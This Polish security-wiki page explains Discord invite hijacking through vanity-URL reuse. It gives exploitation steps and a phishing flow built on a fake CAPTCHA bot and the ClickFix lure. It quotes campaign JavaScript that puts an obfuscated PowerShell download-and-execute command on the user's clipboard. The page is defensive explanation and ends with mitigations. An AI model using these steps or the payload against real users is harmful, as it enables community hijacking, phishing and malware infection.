# <span class="translation-source-anchor" id="discord-invite-hijacking"></span>Przejęcie zaproszeń Discorda

{{#include ../../banners/hacktricks-training.md}}

Przejęcie zaproszeń Discorda wykorzystuje zasady ponownego użycia niestandardowych linków niestandardowych: wygasły kod tymczasowego zaproszenia lub usunięty kod stałego zaproszenia składający się wyłącznie z małych liter i cyfr może zostać zarejestrowany jako niestandardowy link na serwerze z poziomem wzmocnienia 3. Niestandardowy link może również stać się dostępny, gdy jego pierwotny serwer utraci poziom wzmocnienia 3; w przypadku tymczasowego zaproszenia zapisanego wielkimi literami atakujący może wcześniej zarejestrować jego małoliterową postać jako niestandardowy link, gdy zwykłe zaproszenie jest nadal aktywne, ale przekierowanie rozpocznie się dopiero po wygaśnięciu tego zaproszenia.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="invite-types-and-hijack-risk"></span>Typy zaproszeń i ryzyko przejęcia

Zaobserwowane ryzyko różni się w zależności od typu zaproszenia:<sup>[[1]](#references)[[2]](#references)</sup>

| Typ zaproszenia           | Możliwość przejęcia? | Warunek / Uwagi                                                                                       |
|-----------------------|-------------|------------------------------------------------------------------------------------------------------------|
| Tymczasowy link zaproszenia | ✅          | Po wygaśnięciu kod staje się dostępny i może zostać ponownie zarejestrowany jako niestandardowy URL przez serwer z aktywnym wzmocnieniem. |
| Stały link zaproszenia | ⚠️          | Jeśli kod zostanie usunięty i składa się wyłącznie z małych liter i cyfr, może ponownie stać się dostępny.        |
| Niestandardowy link    | ✅          | Jeśli pierwotny serwer utraci poziom wzmocnienia 3, jego niestandardowy link zaproszenia stanie się dostępny do ponownej rejestracji.    |

## <span class="translation-source-anchor" id="exploitation-steps"></span>Etapy wykorzystania

1. Rozpoznanie
   - Monitoruj publiczne źródła (fora, media społecznościowe, kanały Telegrama) w poszukiwaniu linków zaproszeń pasujących do wzorca `discord.gg/{code}` lub `discord.com/invite/{code}`.<sup>[[1]](#references)</sup>
   - Zbierz interesujące kody zaproszeń (tymczasowe lub niestandardowe).<sup>[[1]](#references)</sup>
2. Wstępna rejestracja
   - Utwórz serwer Discord z uprawnieniami wzmocnienia poziomu 3 lub skorzystaj z istniejącego.<sup>[[1]](#references)[[2]](#references)</sup>
   - W **Ustawieniach serwera → Niestandardowy URL** spróbuj przypisać docelowy kod zaproszenia. Jeśli zostanie zaakceptowany, kod zostanie zarezerwowany przez złośliwy serwer.<sup>[[1]](#references)</sup>
3. Aktywacja przejęcia
   - W przypadku tymczasowych zaproszeń poczekaj, aż pierwotne zaproszenie wygaśnie (lub usuń je ręcznie, jeśli kontrolujesz źródło).<sup>[[1]](#references)</sup>
   - W przypadku kodów zawierających wielkie litery wariant złożony wyłącznie z małych liter można przejąć natychmiast, jednak przekierowanie zaczyna działać dopiero po wygaśnięciu kodu.<sup>[[1]](#references)</sup>
4. Ciche przekierowanie
   - Użytkownicy odwiedzający stary link są płynnie przekierowywani na serwer kontrolowany przez atakującego, gdy przejęcie staje się aktywne.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="phishing-flow-via-discord-server"></span>Przebieg phishingu za pośrednictwem serwera Discord

1. Ogranicz kanały serwera tak, aby widoczny był tylko kanał **#verify** .<sup>[[1]](#references)</sup>
2. Uruchom bota (np. **Safeguard#0786**), który poprosi nowych użytkowników o weryfikację przez OAuth2.<sup>[[1]](#references)</sup>
3. Bot przekierowuje użytkowników do witryny phishingowej (np. `captchaguard.me`) pod pretekstem przejścia CAPTCHA lub weryfikacji.<sup>[[1]](#references)</sup>
4. Zastosuj sztuczkę UX **ClickFix** :<sup>[[1]](#references)</sup>
   - Wyświetl komunikat o błędzie CAPTCHA.
   - Poproś użytkowników o otwarcie okna **Win+R** , wklejenie wcześniej załadowanego polecenia PowerShell i naciśnięcie klawisza Enter.

### <span class="translation-source-anchor" id="clickfix-clipboard-injection-example"></span>Przykład wstrzyknięcia do schowka ClickFix

W kampanii wykorzystano JavaScript do skopiowania złośliwego polecenia PowerShell do schowka:<sup>[[1]](#references)</sup>

```javascript
// Copy malicious PowerShell command to clipboard
const cmd = `powershell -NoExit -Command "$r='NJjeywEMXp3L3Fmcv02bj5ibpJWZ0NXYw9yL6MHc0RHa';` +
            `$u=($r[-1..-($r.Length)]-join '');` +
            `$url=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($u));` +
            `iex (iwr -Uri $url)"`;
navigator.clipboard.writeText(cmd);
```

To podejście pozwala uniknąć bezpośredniego pobierania plików i wykorzystuje znane elementy interfejsu, aby zmniejszyć czujność użytkowników.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="mitigations"></span>Środki zaradcze

- Preferuj stałe linki zaproszeń i upewnij się, że kod zawiera co najmniej jedną wielką literę; usuniętych stałych kodów zawierających wielkie litery nie można ponownie wykorzystać jako niestandardowych linków.<sup>[[1]](#references)</sup>
- Regularnie zmieniaj kody zaproszeń i unieważniaj stare linki.
- Monitoruj status ulepszeń serwera Discord oraz próby przejęcia niestandardowego adresu URL.<sup>[[1]](#references)[[2]](#references)</sup>
- Ucz użytkowników, jak sprawdzać autentyczność serwera i unikać uruchamiania poleceń wklejonych ze schowka.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Od zaufania do zagrożenia: przejęte zaproszenia Discorda wykorzystane do wieloetapowego dostarczania złośliwego oprogramowania](https://research.checkpoint.com/2025/from-trust-to-threat-hijacked-discord-invites-used-for-multi-stage-malware-delivery/)
- [2] [Niestandardowy link zaproszenia – pomoc techniczna Discorda](https://support.discord.com/hc/en-us/articles/115001542132-Custom-Invite-Link)

{{#include ../../banners/hacktricks-training.md}}
